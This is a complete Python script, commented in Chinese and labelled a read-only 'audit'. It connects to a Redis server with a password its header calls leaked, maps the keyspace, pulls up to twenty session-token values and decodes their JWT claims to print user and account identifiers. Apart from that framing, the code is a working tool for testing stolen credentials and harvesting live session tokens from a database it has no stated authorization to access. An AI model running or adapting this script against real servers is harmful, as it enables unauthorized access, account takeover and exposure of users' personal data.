#!/usr/bin/env python3
# 最小 RESP 只读审计：判定泄露口令是否可用 + 统计键空间 + 抽取会话 JWT
# 用法: python3 redis_audit.py <HOST> <PORT> <PASSWORD> [MATCH]
import socket, sys, base64, json, time

def enc(*args):
    out = b"*%d\r\n" % len(args)
    for a in args:
        b = str(a).encode()
        out += b"$%d\r\n%s\r\n" % (len(b), b)
    return out

class R:
    def __init__(self, host, port, timeout=8):
        self.s = socket.create_connection((host, port), timeout=timeout)
        self.buf = b""
    def _fill(self):
        c = self.s.recv(65536)
        if not c:
            raise EOFError
        self.buf += c
    def _line(self):
        while b"\r\n" not in self.buf:
            self._fill()
        line, self.buf = self.buf.split(b"\r\n", 1)
        return line
    def _exact(self, n):
        while len(self.buf) < n + 2:
            self._fill()
        data, self.buf = self.buf[:n], self.buf[n + 2:]
        return data
    def cmd(self, *args):
        self.s.sendall(enc(*args))
        return self._read()
    def _read(self):
        line = self._line()
        t, rest = line[:1], line[1:]
        if t in (b"+", b"-"):
            return rest.decode(errors="replace")
        if t == b":":
            return int(rest)
        if t == b"$":
            n = int(rest)
            if n == -1:
                return None
            return self._exact(n).decode(errors="replace")
        if t == b"*":
            n = int(rest)
            if n == -1:
                return None
            return [self._read() for _ in range(n)]
        return line.decode(errors="replace")

def main():
    host, port, pwd = sys.argv[1], int(sys.argv[2]), sys.argv[3]
    match = sys.argv[4] if len(sys.argv) > 4 else None
    r = R(host, port)
    print("[*] PING(unauth) =", r.cmd("PING"))
    print("[*] AUTH         =", r.cmd("AUTH", pwd))
    print("[*] KEYSpace     =\n" + str(r.cmd("INFO", "keyspace")))
    print("[*] DBSIZE       =", r.cmd("DBSIZE"))

    types, prefixes = {}, {}
    keys = []
    cur = "0"
    while True:
        res = r.cmd("SCAN", cur, "COUNT", 500)
        cur = res[0]
        batch = res[1]
        for k in batch:
            keys.append(k)
            t = r.cmd("TYPE", k)
            types[t] = types.get(t, 0) + 1
            p = k.split(":")[0]
            prefixes[p] = prefixes.get(p, 0) + 1
        if cur == "0":
            break
    print("[*] total keys =", len(keys), "types =", types)
    print("[*] prefixes   =", dict(sorted(prefixes.items(), key=lambda x: -x[1])))

    # 抽取 JWT 型会话键（只 GET，不写）
    pat = match or "*:token:*"
    cur, hits = "0", []
    while True:
        res = r.cmd("SCAN", cur, "MATCH", pat, "COUNT", 2000)
        cur = res[0]
        hits += res[1]
        if cur == "0":
            break
    print("[*] token-like keys =", len(hits))
    for k in hits[:20]:
        v = r.cmd("GET", k)
        if not v or v.count(".") != 2:
            continue
        payload = v.split(".")[1]
        payload += "=" * (-len(payload) % 4)
        try:
            claim = json.loads(base64.urlsafe_b64decode(payload.replace("-", "+").replace("_", "/")))
        except Exception:
            continue
        print("   ", k, "->", {x: claim.get(x) for x in ("sub", "userId", "account", "loginAccount", "exp")})

if __name__ == "__main__":
    main()